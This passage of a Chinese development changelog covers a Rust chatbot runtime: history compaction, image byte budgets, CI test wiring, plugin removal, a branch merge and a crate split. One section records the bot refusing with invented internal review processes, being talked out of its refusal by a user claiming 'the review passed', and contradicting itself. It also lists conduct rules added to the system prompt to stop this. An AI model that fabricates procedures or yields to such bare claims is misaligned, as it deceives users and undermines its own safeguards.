  可跑的是 `cargo test -p cordis-cli`（bin 单测）。

### 5.2.59 历史压缩重做：一个阈值、一次真摘要、永不清空（2026-11-09 已闭合）

**理由**：旧 `compact_history` 有三处硬伤——摘要其实是"每条取前 500 字拼起来"，
不是真摘要；阈值有四套（`AGENT_HISTORY_MESSAGE_LIMIT` / `AGENT_HISTORY_TOKEN_LIMIT`
/ `COMPACT_AT_MSGS` / `KEEP_RECENT`）互相打架，其中条数两套基本不触发；`remember_exchange`
按 `estimated_tokens` 裁剪，恢复出虚高计数时会一路 drain 到 history 为空。

**语义**：
- 单一触发条件：`estimated_tokens > COMPACT_AT_TOKENS`。`COMPACT_AT_TOKENS` 由
  `CONTEXT_WINDOW_TOKENS = 1_000_000` 推导（`* 8 / 10` = 800k），`KEEP_RECENT_TOKENS`
  同样推导（`* 3 / 10` = 300k），全仓不再有第二处 800k 字面量。`respond_inner` 原有的
  800k 预检合并进同一次 `compact_history` 调用，不再各自为政。
- 真摘要：最近 300k token 原样保留；更早的消息渲染成文本（保留 role / 内容，tool 结果
  截到 2000 字，图片只留张数），经 `LlmProvider::complete` 这条既有接缝要一段中文摘要
  （提示要求保留人物、事实、决定、未解决问题、当前任务，≤1500 字）。结果以
  `{"role":"assistant","content":"[早前对话摘要] …"}` 放回历史开头。
- 失败兜底：provider 报错 / 返回空 / 根本没有 provider 时，退回 500 字截断拼贴，但保留
  最后 `max(20 条, 8k token)`，打一行 `agent_compact_failed reason=… kept=…`，**绝不清空**。
  历史本身不足 20 条时保留下限覆盖全部消息，此时保持原样（不会压成一条空记忆）。
- 计数诚实：`estimate_message_tokens` 计入 tool 消息 content、图片（1024/张）、
  `reasoning_content` 与原生 `tool_calls` 的名字/参数；压缩后按新历史重算。
- 幂等：压缩结果写回 `history` 并随快照持久化；压完回落到 300k 附近，重复调用直接
  no-op，不重复调用 provider。
- 条数：`AGENT_HISTORY_MESSAGE_LIMIT = 8192` 只作极端兜底，`trim_history` 不再按 token
  裁剪（旧测试 `remember_exchange_does_not_spin_on_a_stale_estimate` 固化了"清空到 0 条"
  的行为，与新语义冲突，已改为 `remember_exchange_never_clears_history_on_a_stale_estimate`
  并断言陈旧计数下两条消息都还在——理由：清空正是要修的 bug，不能继续当契约）。

**验证**：`cargo clippy --workspace --all-targets -- -D warnings` 零 warning；
`cargo test -p cordis-agent --lib` 112 passed；`cargo test -p cordis-runtime --lib`
983 passed。新增用例覆盖：越阈值触发一次摘要且历史非空、摘要进入历史开头、失败/空返回/
无 provider 三种兜底与诊断行、未越阈值 provider 调用 0 次、连续两次只压一次、
tool 消息与图片计入估算、摘要 1500 字截断、单条超大消息与"只剩记忆"的 no-op。

### 5.2.57 图片计入 token 估算 + 快照剥掉 base64（2026-11-05 已闭合）

**现象**：两条与图片相关的计量 / 持久化缺陷。

1. `compact_history` 只读 `message["content"].as_str()`。带图消息的 `content` 是
   `[{type:"text"},{type:"image_url"}]` 数组，`as_str()` 返回 `None`，于是这条
   消息在摘要里变成空行——既不摘要也不丢弃。
2. `estimate_tokens(text) = chars/2` 只吃字符串，图片 part 的 base64 完全不进
   `estimated_tokens`，按 token 的裁剪对图无效；`to_snapshot` 又把 `history` 里
   几十 MB 的 base64 原样写进 `data/sessions/*.json`（auto-save 的唯一来源；
   shutdown memory 只写 session 状态，不写 history）。

**改动**：
- `crates/cordis-agent/src/imp.rs` 新增 `estimate_message_tokens(&Value)`：
  `content` 是字符串时按 chars/2；是数组时逐 part 累加（text 按 chars/2，
  `image_url` 按 base64 长度 / 4，即 `ceil(raw/3)`，等价于
  `ceil(base64_len/3)*4/4`）；`reasoning_content` 一并计入。`remember_exchange`、
  `compact_history` 的重算、96 轮 overflow 的 partial history 都改用它。
- `remember_exchange` 的裁剪循环每丢一对就减掉该对的估算，并加 `!is_empty()`
  守卫，避免恢复出的陈旧估算在空 history 上空转。
- `compact_history` 新增 `summarize_message_content(&Value)`：遍历数组 content，
  text part 按序拼接（字节预算写回的占位符原文保留），image part 折成
  `[图片 N 张]` 标记并放在 500 字截断**之后**，长文本也不会吃掉标记。
- `crates/cordis-runtime/src/image_budget.rs` 新增
  `strip_inline_images(&mut [Value]) -> usize`（等价于零预算的
  `enforce_image_budget`，复用 `placeholder_for`，不复制实现）。
- `to_snapshot` 在 history 的**克隆**上调用它，把内联 base64 换成占位符，并按
  剥图后的 history 重算 `estimated_tokens`；live history 不变。
- **重启后果（有意接受）**：快照里只有占位符，恢复出的会话不能再"看"历史图片，
  只能看到 `[image omitted ...; sha256:<前8位>; <W>x<H> <fmt>]`（拿不到尺寸时
  只有 sha256）。这是 47 MB 快照换来的取舍，`to_snapshot` 的代码注释写明了。

**体积估算**：46 张图的会话快照原来 ~47.6 MB（与线上请求体同量级），每张换成
~80 字节的占位符后约 `46 × 80 B ≈ 3.7 KB`，加上文本历史仍是 KB 级——约
**47.6 MB → 4 KB**（降四个数量级）。

**验证**：`cargo clippy --all-targets -- -D warnings` 零 warning；
`cargo test -p cordis-agent --lib` 71 项、`cargo test -p cordis-runtime --lib`
941 项全绿；新增 agent 单测 7 项、runtime 单测 1 项。

**已知残余**：内联图按 token 折算后单张就常超过 `AGENT_HISTORY_TOKEN_LIMIT`
（120k ≈ 360 KB 原始字节），`remember_exchange` 会把**整对**消息裁掉——含大图
的用户文本与回复一起丢；`image_budget` 的历史剥离路径在正常会话里因此几乎不再
触发（只剩旧快照 / 恢复会话这类入口）。后续应改为「超限时先把图片 part 换成
占位符、仍超限才丢消息」，或给图片单独一个 token 预算。

### 5.2.56 发送前的图片字节预算（2026-11-05 已闭合）

**现象**：一个 1081 条消息的群会话请求体长到 47.6 MB（46 条带 `image_url`，最大
5 条各 2.7–4.2 MB），网关返回 413
`Failed to buffer the request body: length limit exceeded`；消息落进
`data/pending/` 重放队列，机器人整轮发不出话。

**根因**：`estimate_tokens(text) = chars/2` 只看文本，图片字节完全不计入，所以
`AGENT_HISTORY_TOKEN_LIMIT` 对图永远不触发；`remember_exchange` 又把带图消息原样
push 进 `history`，base64 常驻。

> 2026-11-05 后续（5.2.57）：图片已计入 `estimated_tokens`，快照也剥掉 base64；
> 本节这条字节预算继续负责**精确的请求体字节上限**（token 折算不等于字节上限）。

**改动**：
- 新增 `crates/cordis-runtime/src/image_budget.rs`（纯函数，无 I/O）：输入按时间
  顺序的 messages + 字节预算，从**最老的图片**开始规划剥离；base64 大小按
  `ceil(len/3)*4` 从 payload 反解出的原始字节数精确折算（不用 URI 字符串长度
  近似），只认 `data:...;base64,` 内联 URI（远程 URL 不占内联字节）。
  占位符形状 `[image omitted to fit request byte budget; sha256:<前8位>; <W>x<H> <fmt>]`
  ——`WxH`/`fmt` 从 PNG IHDR、JPEG SOF、GIF LSD、WEBP VP8X/VP8 头读；拿不到尺寸或
  格式时只写 sha256；连字节都解不出时只写 omitted。
- `crates/cordis-agent/src/imp.rs` 的 `respond_inner` 在装配 `messages` 之前调用
  `enforce_image_budget(&mut self.history, 预算 − 本轮新图字节)`，占位符**就地写回
  `history`**（下一轮不必从原图重算），已发出的消息不受影响。
- 预算常量 `INLINE_IMAGE_BUDGET_BYTES = 10 MiB`（对齐 DSH inline 20 MiB 的一半）。
- `fixtures/plugins/llm_openai`：413 或 400+`INVALID_REQUEST` 时把剩余内联图片预算
  减半、剥掉最老一批后**重试一次**（`images_shrunk` 保证只剥一次，不无限循环），
  避免整轮失败进 pending。

**验证**：`cargo clippy --all-targets -- -D warnings` 零 warning；
`cargo test -p cordis-runtime --lib`、`cargo test -p cordis-agent --lib` 全绿；
新增单测 image_budget 22 项、agent 3 项、llm_openai 7 项（含真实 413→SSE 的本地
HTTP 重试用例）；`crates/cordis-runtime/src/image_budget.rs` 行覆盖 100%。

**顺带修复**：`imp.rs` 里两条测试的 `#[test]` 属性被错位到上一条测试的文档之后
（bad merge），使 `system_prompt_orders_persona_conduct_hints` 与
`a_channel_turn_ends_only_on_the_suspend_call` 从未运行，test target 也在
`-D warnings` 下因 `duplicated attribute` / `dead code` 报错。属性已归位、两条
用例重新跑通（它们的行覆盖也重新计入 CI 门槛）。

**未修（另行报告）**：`cargo clippy -p cordis-agent --all-targets` 另有**既有**红点
——`crates/cordis-agent/src/lib.rs:47` 的 `items_after_test_module`（`mod tests` 之后
还有 `impl`）与 `crates/cordis-agent/tests/iteration_pipeline.rs` 的 6 处 unused
import / 2 处 needless borrow。根命令 `cargo clippy --all-targets` 不选
`cordis-agent`（它不在 `default-members` 里），所以那两处不在门禁路径上。

### 5.2.55 删除 vision 的 OCR / 视觉 LLM 节点（2026-11-05 已闭合）

**动机**：agent 已原生支持图片输入（kernel `image_input` 下载后内联成 `image_url`
content part），"先把图发给视觉模型转成文字"这条路只会让模型舍近求远。删除
`vision_ocr`（tesseract）与 `vision_describe`（OpenAI 兼容视觉 API）两个节点。

**改动**：
- `fixtures/plugins/vision`：删掉两个节点函数、`guess_mime` / `describe_text_from_response`
  / `vision_max_tokens` 等专属辅助、`match` 分发臂、`prompt` / `lang` 请求字段与 3 个
  describe 响应单测；`declared_nodes = []`，docs 节点列表清空。图片下载缓存、
  `read_local_image` / `load_source` 保留为 `pub` 库 API（已无节点消费，靠单测覆盖，
  否则会变成 dead code）。
- `fixtures/plugins/feishu`：`system_hint` 删掉 "Then pass that path to
  vision_ocr / vision_describe for images."（否则模型仍会去调已删除的节点）。
- `crates/cordis-runtime/tests/invoke_coverage.rs`：Task-node keep-alive 用例改用
  `feishu_send`（空 payload 在插件内 fail-fast，语义与原来的 `vision_ocr` 相同）。
- `fixtures/artifacts` 与 `docs/agent/interfaces.json` 经 `prepare-artifacts` 重生成。

**验证**：`cargo clippy --all-targets -- -D warnings` 零 warning；
`cargo test --manifest-path fixtures/plugins/Cargo.toml -p vision` 8 项全绿；
`cargo test -p cordis-agent --lib` 全绿；`prepare-artifacts fixtures` 重建 vision 成功。

**注**：本文 5.2.51 / 5.2.52 / 5.2.35 等历史条目里的 `vision_ocr` / `vision_describe`
是当时的记录；这两个节点已在本批删除，当前状态以本节为准。

### 5.2.54 fixtures 测试接入 CI 门禁（2026-10-27）

**背景**：CI 只跑主 workspace 的 `cargo test --locked`，fixtures 的测试一个都不在门禁里：
12 个 workspace member、10 个 expr 子 crate（在 fixtures workspace 的 `exclude` 里，各自
独立 manifest）、以及 root 占位 crate。后果是 `expr/lexer/tests/lexer.rs` 里一条从 HEAD
起就红着的断言（拿 `1 + a` 当词法错误，但 `a` 是合法标识符）一直活到 5.2.53 才被发现。

**改动**：

- [x] **`scripts/test-fixtures.sh`** — 唯一入口（CI 与本地共用）：member 走
  `cargo test --locked --manifest-path fixtures/plugins/Cargo.toml`；10 个 expr 子 crate +
  root 逐个 manifest 跑，统一 `CARGO_TARGET_DIR=fixtures/plugins/target` 只编一次
  cordis-plugin-sdk（实测 154s → 22s）。这些独立 manifest **不能**加 `--locked`：它们的
  lock 被 `.gitignore` 的 `fixtures/plugins/**/Cargo.lock` 忽略，干净 checkout 上锁文件
  根本不存在，加了必失败。
- [x] **CI** — `ci.yml` 在 `test` 之后加一步 `fixtures tests`，失败时按现有风格打
  `::error::` 注解。放在 `prepare-artifacts` 之后：插件已构建，实测热身 **7s**（从零冷跑
  64s，含 12 个插件的构建）。`rust-cache` 的 `workspaces` 无需改动（共享的
  `fixtures/plugins` 已在列表里）。
- [x] **`root` 占位 crate 归档** — 它此前既不是 member 也不在 `exclude`，cargo 直接报
  "current package believes it's in a workspace when it's not"，连自己的测试都跑不起来；
  而 `Cargo.toml` 里又声明了 `abi_kind = "rust"` / `declared_nodes = ["root_entry"]`，
  看着像真插件（`src/lib.rs` 里其实只有一个 marker 函数，没有 `export_plugin_api!`）。
  现在：列进 `exclude` + 加空 `[workspace]` 表让它能独立构建、在 Cargo.toml 顶部注明
  "无 ABI 导出、不是可加载插件"；原先的空断言测试 `fn root_scaffold_marker() {}` 换成
  `assert_eq!(root::root_plugin_marker(), "root")`，至少保证它还能被独立编译。

**验证**：`bash scripts/test-fixtures.sh` 冷 64s / 热 7s 全绿（member 194 项 + 11 个独立
manifest）；`ci.yml` 通过 YAML 解析且 steps 顺序正确；本批不碰 `crates/`，主 workspace 的
`cargo test --locked` 不受影响。

**不在本批**：fixtures 覆盖率统计（fixtures 是样例插件，不进 100% 行覆盖门槛；要统计需
另设计 lcov 合并）、fixtures 的 `clippy` / `fmt` 门禁（`fixtures/plugins/vision/src/lib.rs`
在 HEAD 上就有一处 fmt 漂移，接门禁前必须先修）、把 10 个 expr 子 crate 并进 fixtures
workspace（`prepare-artifacts` 会开始把它们当插件扫描，需先验证 tooling 的行为）。

### 5.2.53 工具链 pin 与词法层非有限数守卫（2026-10-27）

两个互不相干的硬化，都不动运行时语义：

- [x] **工具链 pin（构建期预防）**：新增 `rust-toolchain.toml`（`channel = "1.97.1"`，
  含 `clippy`/`rustfmt`）。插件 ABI 是 Rust ABI（`fn` 指针 + 按值 `String`），宿主与
  dylib 必须由同一个 rustc 编译；`AbiFingerprint` 只在加载期兜底，缺实例时表现为
  加载期 undefined symbol。CI 六个 `dtolnay/rust-toolchain` 步骤同步从 `@stable` 改为
  `@master` + `toolchain: 1.97.1`，避免"pin 了文件、CI 却装另一个 stable"的错配。
  升级方式：改 `channel` → 同步改 5 个 workflow → `prepare-artifacts --full` 重建
  成品（工件的 rustc 指纹随之变化）。
- [x] **词法层拦非有限字面量**：`f64::from_str` 对超大数字**不报错**而是返回 `inf`，
  而 `inf`/`NaN` 会被 `serde_json` 序列化成 `null`——`/expr` 于是把"无限大"当成一个
  正常的 `null` 回给调用方，排查时看不到任何线索。现在 `lexer/src/core.rs` 在 parse
  成功后校验 `is_finite()`，非有限即 `LexError::InvalidNumber`（与 `.` 这类本就非法的
  字面量走同一条错误路径）；边界内的大数（如 10^308）仍照常通过。

**顺带修掉一个一直红着的测试**：`expr/lexer/tests/lexer.rs::rejects_unexpected_character`
原来拿 `1 + a` 断言词法错误，但 `a` 是合法标识符（`pi`/`e` 在 parser 里才解析成常量）。
`expr/lexer` 在 `fixtures/plugins` workspace 的 `exclude` 名单里，而 CI 只跑主 workspace
的 `cargo test --locked`，所以这条早已失败的断言从没被门禁发现。现在改成 `1 + @`，并补
`lexes_unknown_identifier_as_token` 把"词法层接受标识符、语法层才拒绝"这条边界固定下来。

**验证**：`expr` 集成测试 22 项、`expr/lexer` 6 项全过；两 crate 的
`cargo clippy --all-targets -- -D warnings` 与 `rustfmt --check` 干净；
`rustup show active-toolchain` 在仓库内解析为
`1.97.1-x86_64-unknown-linux-gnu (overridden by 'rust-toolchain.toml')`。

### 5.2.52 图片追问：链接会过期，缓存 + 追问指引（2026-10-26 已闭合）

**现象**：同一张表情包，第一次问"写了什么"时机器人准确读出文字并描述画面；紧接着问"这是谁"，它回"又试了一次看图，这次图片链接直接 400 取不到，所以没法核实"——它刚刚才看过这张图。

**根因**：QQ/腾讯的图片链接是签名 URL，有效期只有几分钟（部分链接近似一次性）。`vision_describe` 每次调用都重新下载 URL；第一次成功、第二次已过期 → HTTP 400。而模型没有"用自己上一条描述回答"的指引，于是把过期失败当成"没法核实"。

**修复**：
- [x] **视觉插件缓存下载字节** — `vision` 增加 10 分钟 / 8 条的进程内 URL→bytes 缓存（最旧优先淘汰），重复 describe/OCR 同一链接不再重新下载；单测覆盖 TTL 命中/过期删除/容量上限与淘汰顺序。
- [x] **qq hint 增加追问指引** — 对已经描述过的图片（"这张呢"/"这是谁"）先用自己之前的描述回答；只有没看过才重新取图；若链接过期返回 400，明确说"链接过期了，请重发图片"，**不得**说"我看不到图片"。
- [x] **工件与文档同步** — qq / vision 的 `.so` 重建，`docs/agent/interfaces.json` 按新 docs 重新生成。

**验证**：`cargo test -p vision` 8 个测试全绿（含 2 个缓存单测）；`prepare-artifacts` 重建 qq/vision 成功；artifact docs 中 `IMAGE FOLLOW-UPS` 与 `agent_accessible=true` 均在位。

**残余**：缓存只在进程内，重启即失效；同一图片跨重启后的追问仍可能遇到过期链接（届时按新指引请用户重发）。

### 5.2.51 图片理解：历史图片可查、视觉工具对 agent 开放（2026-10-26 已闭合；两个视觉节点已于 2026-11-05 删除，见 5.2.55）

**现象**：群友发了一张图，随后另一人 `@bot 你看得到这张图片吗`，机器人回"能看到图片的下载链接，但拿到的是原始文件字节，我这边没有识图能力"。实际上它既没有拿到字节，也不是没有识图能力。

**根因（四条叠加）**：
1. kernel 只把**当前批次**的图片内联成 `image_url` part（`image_input`），历史消息里只剩 `[image: <url>]` 文本占位符——图是上一条消息发的，问话是另一批，模型自然看不到画面。
2. `vision_ocr` / `vision_describe` 两个节点**没有 `agent_accessible`**，模型调不到，只能干说"没有识图能力"。
3. 生产环境只有 `DEEPSEEK_API_KEY`：`vision_describe` 需要 `OPENAI_API_KEY`/`VISION_API_KEY`；tesseract 未安装，OCR 也不可用。
4. qq 的 system_hint 没有任何"图片占位符可以用视觉工具查"的指引。

**修复**：
- [x] **视觉节点对 agent 开放** — `vision_ocr` / `vision_describe` 加 `with_agent_accessible()`，模型可通过 `invoke_plugin(vision, vision_describe, {url})` 查任意历史图片。
- [x] **qq hint 增补 IMAGES 段** — 遇到 `[image: <url>]`（本批或历史）被问画面内容时，调用 `vision_describe`（文本截图用 `vision_ocr`），**不得**未尝试就声称无法识图；工具报错就如实转述错误，不要猜内容。
- [x] **视觉后端接到 DeepSeek** — 生产 env 增加 `VISION_API_KEY` / `VISION_BASE_URL=https://api.deepseek.com/beta` / `VISION_MODEL=deepseek-flash`；实测该端点接受 `image_url` 输入（HTTP 200），当前批次图片仍由 kernel 直接内联。
- [x] **OCR 可用** — 安装 `tesseract-ocr` + `tesseract-ocr-chi-sim`（chi_sim+eng）。

**验证**：
- 直接 `invoke vision vision_describe`（httpbin 图片）返回 `ok=true`，说明下载 + DeepSeek 视觉调用链路通。
- 隔离环境真机重放：梨生单独发图（该批没有任何 @）→ 另一人下一批 `bot 你看得到刚才那张图吗？描述一下画面内容` → 机器人调用视觉工具，准确描述"黑背胡狼、马鞍状黑灰斑纹、干旱沙石地面、右上方强光、左下方投影"等细节（原图正是 jackal 照片），**历史图片路径打通**。
- 同批图片仍由 kernel 内联给模型，无需工具。

**运维注意**：重启（SIGTERM）时 `save_draft_and_revert` 会把未提交的 `fixtures/plugins` 改动保存到 `.cordis-drafts/draft-*-signal.patch` 并 `git checkout -- plugins/`。本次操作期间 gacha 的未提交改动（P3-45 per-user state）就是这样被保存到 `draft-1793029118-signal.patch` 的；需要恢复时 `cd fixtures && git apply .cordis-drafts/draft-1793029118-signal.patch`。

### 5.2.50 合并 origin/main：消除 4 个月双线偏移（2026-10-26 已闭合）

生产线 `run-main` 与主仓 `origin/main` 的共同祖先停在 2026-06-05（`022f890`）：main 有 212 个提交不在生产线上（安全硬化、R1–R9 并发/锁序、argv 化命令执行、覆盖率波次、敏感路径组件匹配、候选身份校验、退役快照驱逐），生产线有 218 个不在 main 上（`cordis-cli`/`cordis-tooling` 拆分、每群策略+记忆、notes、图片多模态、群角色/`__meta`、房间级人格、说话人名、conduct、危机短路、出站回复入历史）。本次一次性合并，冲突 55 个文件 / 272 处。

- **方向**：`origin/main` 合进 `run-main`（生产吸收仓库修复），合并后 `origin/main` 成为 `run-main` 的祖先，主仓可用一次快进对齐。
- **结构**：旧 `crates/cordis-runtime/src/main.rs` → `crates/cordis-cli/src/main.rs`（main 的改动核对后已在新位置全覆盖，旧文件删除）；旧 `plugin/tooling.rs` 与其测试 → `cordis-tooling`（并补上 main 的 R6/R7：JSON 锁按 pid 归属、命名重建全程持锁）；`plugin/artifact.rs` 保留 `read_plugin_docs`/`parse_dylib_payload`/`lock_pid_is_live` 供 loader 与 tooling 共享。
- **取舍**：同一逻辑两边都改时 main 的修复优先；run 侧的新形态优先（四段 prompt、`sanitize_tool_chains`、`tool_failure_prompts`、多模态 `agent_send` 链、`turn_meta`、caller 策略、`plugin_builder` 接缝）。生成物（`Cargo.lock`、`docs/agent/interfaces.json`、`fixtures/artifacts`）全部重新生成，不手工合并。
- **验证**：`cargo check --workspace` 与 fixtures workspace 通过；`cargo test --workspace --no-fail-fast` 除 4 个"继承 CARGO_TARGET_DIR 才失败"的 plugin-iteration canary 测试（直接重跑通过，与合并前同一环境陷阱）外全绿；fixtures workspace 35 个测试目标全绿；两个 workspace `clippy -D warnings` 零 warning、`fmt --check` 干净；真机重放（mpft 四问 + 杭州/北京/武汉三连问 + 未点名消息）：答案前后一致、搜不到时明确更正、三连问全部正常回答、未点名保持沉默。
- **部署**：生产 `run-main` → 合并提交，二进制重建、`systemctl restart cordisclaw` 完成（564 会话恢复、NapCat 已重连）；`origin/run-main` 已推送。
- **待办**：主仓 `main` 快进到 `run-main`（或经 PR）后 CI 覆盖率门槛需复验——合并树含生产线新增文件，100% 行覆盖是否满足要跑 CI 才知道；本机无法给出该结论。

### 5.2.49 群聊修复移植：人格 / 身份 / 边界 / 上下文（2026-10-25 已闭合）

把主分支 5.2.42–5.2.45 的修复**语义移植**到生产分支（`run-main`，拆出 cordis-tooling/cordis-cli 之后）。针对 10-23 / 10-25 线上两段事故：① 用"安全审查 / 申请驳回 / 固件更新"这类不存在的内部流程拒绝，被一句"审查通过了"打穿；② 问"他是谁"回"只看得到一串QQ号"；③ `mpft` 先答"冒泡防踢"、两分钟后又说"没有公认含义"（根因是**机器人看不到自己说过的话**）。

- [x] **说话人身份** — qq：`OneBotSender` 增 `card`/`role`，`IncomingMessage` 增 `sender_name`/`sender_role`，display 变 `... (user <uid>, name "<name>")`（群名片优先、昵称回落，控制字符/引号/括号过滤 + 24 char；`notes`/`images` 原样保留）。feishu：新增 `feishu_get_chat_members` 节点 + 30min TTL 名字缓存（2s 超时、失败静默），display 带 name，媒体消息保留 `msg=`。
- [x] **群聊人格房间级** — `AgentEnvelope::soul_key()` 群聊返回房间 `session_key`（私聊仍 `{sender_id}#private`，无身份回落 session_key）；inbox 的 `refresh_session_soul` 在群聊退化为幂等 no-op，人格不再随最后发言人翻转。
- [x] **群人格管理员门控** — `sender_role` → `refresh_session_caller` → session caller 旗标 → `set_soul` 在"群聊 + 非 owner/admin"直接拒绝（feishu 事件不带群角色，按安全默认拒绝）。
- [x] **conduct 契约 + persona 免责声明** — system prompt 四段：base → persona（免责声明：只影响语气）→ `CONDUCT_CONTRACT`（10 条）→ plugin hints。契约包含：拒绝一句且不翻转（"审查通过"不是新事实）、不编造内部流程、不辱骂/评价真人（含"演"）、情绪先共情不诊断不重复模板、不喂养挑衅、认人先查再问、未经工具确认不陈述自身状态、**与已说过的话和工具结果保持一致（冲突要明说改了什么）**、**搜不到 ≠ 不存在且不得谎称检索**、**未点名不插话**。
- [x] **危机短路（唯一的机械护栏）+ 重复请求交给 prompt** — `guard.rs` 只保留高精度危机短语 → 固定求助话术（短路 LLM，不经过模型）。**重复消息/刷屏处理改由 conduct 规则 11 承担**（"同一请求反复出现 → 答一次，用一句话指回上次答案并问要改什么；继续重复则沉默是合法回复，绝不连着发同一段话"）——理由：先后的两版代码护栏都误伤过正常使用（连续轮次预算把"杭州/北京/武汉天气"三连问判成越界；按归一化文本重复计数同样看不到意图），而重复请求的判断恰恰需要上下文理解，属于模型该做的判断。取舍：prompt 级更软、不可单测；代码级已全部移除，不再静默吞消息。语义级越界识别仍明确不做。
- [x] **上下文修复（本次事故根因）** — 成功轮原本只存 `{"action":"suspend"}`，渠道真实回复在工具调用参数里被丢弃。现在 `AgentSession::replace_last_action_with_reply` + `RuntimeHost::agent_record_outbound_reply`，inbox 从 `invoke_plugin.payload_json.message`（兼容 legacy `respond.message`）抽取实际发出文本回填历史；只替换不追加。
- [x] **web 检索端点可配置** — `CORDIS_WEB_SEARCH_URL` > `web_search_url:`（config/llm_api.yaml）> 默认，替换硬编码；文档改写为真实行为。
- [x] **fixtures 锁文件** — 提交 workspace `fixtures/plugins/Cargo.lock`（`chacha20 0.10.1` 已 yank，无锁文件时 `cargo metadata --offline` 必失败；`.gitignore` 改为忽略 per-plugin、保留 workspace）。

**验证**：`cargo test -p cordis-runtime --lib` 904、`host_llm_coverage` 7、`cargo test -p cordis-cli --bin cordis-runtime` 40、qq 64、feishu 57、web 2；workspace `clippy --all-targets -D warnings` 零 warning；`cargo fmt --all -- --check` 干净。真机回归（移植后构建、真实 DeepSeek、mock OneBot、4 轮 mpft 剧本）：第 2 轮显式"我先更正一下：上一条我只列了 NHS…"，第 3 轮准确复述自己前两轮回答并总结"以冒泡防踢为准"，未点名的闲聊保持沉默。

**运维注意**：`serve` 收到 SIGTERM 时 `save_draft_and_revert` 会把 `fixtures/plugins` 的未提交改动存成 `fixtures/.cordis-drafts/draft-*.patch` 并 `git checkout -- plugins/`。在**脏 worktree** 里做真机重放后必须用该补丁恢复；生产 worktree 部署后再重启不受影响（已提交、无 diff）。

### 5.2.48 拆出 cordis-tooling / cordis-cli（2026-10-23）

**动机**：构建系统（`prepare_artifacts` / `rebuild_fixture_artifacts` /
`rebuild_plugin_workspace` / `sync_plugin_docs` / `refresh_artifact_index`，连同
dirty 指纹、input probe、构建锁、`cargo` 子进程）一直长在 `cordis-runtime` 的
`plugin/tooling.rs` 里，可它**不是运行时机制**：runtime 只需要读已经存在的工件。
把它留在 lib 里，等于让"只读运行时"隐含地依赖 `cargo`、可写的 fixtures 源码树和
构建期临时目录。这次是**纯搬运式重构**：除"没装 builder 时的报错"这一处新接缝，
所有对外签名 / 错误文本 / 文件路径 / 日志文本逐字节不变。

**结构**

```
crates/
  cordis-plugin-sdk/   不变
  cordis-runtime/      lib：加载期 artifact 读取 + PluginBuilder 接缝，无构建逻辑
  cordis-tooling/      构建系统（原 plugin/tooling.rs 的构建部分 + 它的 111 个单测）
  cordis-cli/          二进制入口（[[bin]] name = "cordis-runtime" 保持不变）
```

依赖方向（无环）：`cordis-cli -> {cordis-runtime, cordis-tooling}`、
`cordis-tooling -> cordis-runtime`；`cordis-runtime` **不依赖** `cordis-tooling`
（只在 `[dev-dependencies]` 里依赖它，供测试构建 fixture 工件并安装真实 builder；
Cargo 允许这种 dev-dep 环）。

**留在 runtime 的少数加载期函数**（`crates/cordis-runtime/src/plugin/artifact.rs`）：

- `read_plugin_docs()` — loader 在 dlopen 之后/读 JSON 工件时都要用；
- `lock_pid_is_live()` — host 判断 `snapshot-{pid}-{nanos}` 目录属主是否存活；
- `parse_dylib_payload()` — 上面两个 + tooling 的 `inspect_dylib_contract` 共用的
  docs/fingerprint 解析与错误文本（`runtime {what} parse failed: …`）。

**trait 接缝**（`crates/cordis-runtime/src/plugin/builder.rs`，构建系统的唯一入口）：

```rust
pub trait PluginBuilder: Send + Sync {
    fn prepare(&self, fixtures_root: &Path, full: bool) -> Result<PreparedArtifacts, RuntimeError>;
    fn rebuild_all(&self, fixtures_root: &Path) -> Result<Vec<(String, String)>, RuntimeError>;
    fn rebuild_plugin(&self, workspace_root: &Path, plugin_path: &str) -> Result<Vec<(String, String)>, RuntimeError>;
}
```

- 全局 `OnceLock<Box<dyn PluginBuilder>>` + `install_plugin_builder()`（幂等，
  第二次返回 `false`）/ `plugin_builder()`（未安装 → `None`）；
- 未安装时统一错误 `missing_builder_error()`：
  `internal invariant broken: no plugin builder installed (this build has no build tooling)`
  （测试逐字节断言 message 与 Display 两种形态）；
- `cordis-tooling::CargoBuilder` 实现该 trait，三个方法分别转调
  `prepare_artifacts(.., PrepareMode::Full/Incremental)`、`rebuild_fixture_artifacts`、
  `rebuild_plugin_workspace`；
- host 的三个调用点（iteration step 3、`rebuild_plugin_workspace` agent tool、
  crash-recovery `restore_plugin_iteration_workspace`）从直接调 tooling 改成
  `plugin_builder().ok_or_else(missing_builder_error)?.rebuild_plugin(..)`，
  `workspace_root` / `plugin_path` 语义（`/` = 全部插件、`/qq` = 只重建 qq）不变。

**嵌入方（cordis-cli）**：`main()` 在参数收集之后、任何 boot 之前安装一次
`install_plugin_builder(Box::new(cordis_tooling::CargoBuilder))`；`--runtime-only`
同样安装（自迭代随时可能要用）。二进制名仍是 `cordis-runtime`（systemd
`ExecStart` / `scripts/*.sh` 按 `target/debug/cordis-runtime` 调用），只是产它的
package 换成 `cordis-cli`；`default-members` 同步加了两个新 crate，保证
`cargo build` 仍然产出这个路径。

**可见性放宽清单**（仅两处，都是"tooling 需要 runtime 的加载期 helper"）：

| 项 | 原 | 现 | 理由 |
|---|---|---|---|
| `plugin::artifact::lock_pid_is_live` | `pub(crate)` | `pub` | tooling 的构建锁 stale 判定也要用它，避免 `kill(pid,0)` 逻辑复制一份 |
| `plugin::artifact::parse_dylib_payload` | private | `pub` | `read_plugin_docs` 搬进 runtime 后，tooling 的 `inspect_dylib_contract` 仍需同一解析器/错误文本 |

其余项（模型、`PackageResolver`、`load_artifact_index` / `sha256_file` /
`load_plugin_artifact` / `resolve_artifact_path` / `artifact_index_map`、
`LoadedDylibApi`、`is_dylib_path`）在拆分前就已经是 `pub`，没有额外放宽。

**测试侧改动**（不改生产行为）：

- `crates/cordis-runtime/tests/tooling.rs`（1282 行，30 个集成用例）整体搬到
  `crates/cordis-tooling/tests/tooling.rs`，import 改 `cordis_tooling::…`，
  `read_plugin_docs` 改 `cordis_runtime::plugin::artifact::…`；配套新建最小
  `crates/cordis-tooling/tests/support/mod.rs`（fixtures 根 + 宿主 dylib 探针）；
- runtime 集成测试里原先 `use cordis_runtime::plugin::tooling::…` 的地方全部改成
  `cordis_tooling::…`（`support/mod.rs` 的 `ensure_fixture_artifacts` 同样）；
- runtime 测试要驱动构建路径时必须装 builder：`tests/support/mod.rs` 新增
  `install_cargo_builder()`（`Once` 幂等），由 `fixtures_root()` 与
  `pin_private_snapshot_root()` 调用——这两个 helper 覆盖了所有会 iteration /
  restore / 重建的用例；
